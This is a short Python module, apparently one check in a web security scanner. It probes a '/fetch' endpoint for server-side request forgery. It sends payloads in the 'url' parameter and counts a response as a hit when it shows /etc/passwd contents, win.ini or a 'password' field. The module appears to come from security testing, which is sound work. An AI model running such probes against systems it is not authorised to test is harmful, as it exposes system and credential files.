KEY = "ssrf"
SHARED_SESSION = False


def run(attacker):
    attacker._start_clock()
    url = f"{attacker.base_url}/fetch"
    payloads = attacker.payloads(KEY)
    for payload in payloads:
        r = attacker._get(url, params={"url": payload}, timeout=8)
        if r is None:
            continue
        text = r.text or ""
        tlow = text.lower()
        if ("root:x:" in text or "root:!" in text
                or "[fonts]" in tlow or '"password"' in tlow):
            return attacker._ok(
                KEY, f"{url}?url={payload}",
                payload=payload, snippet=text[:200],
                description="El servidor hace peticiones internas sin validar.",
                evidence={"scheme": payload.split(":", 1)[0]},
            )
    return attacker._fail(KEY, url, payload=payloads[0])
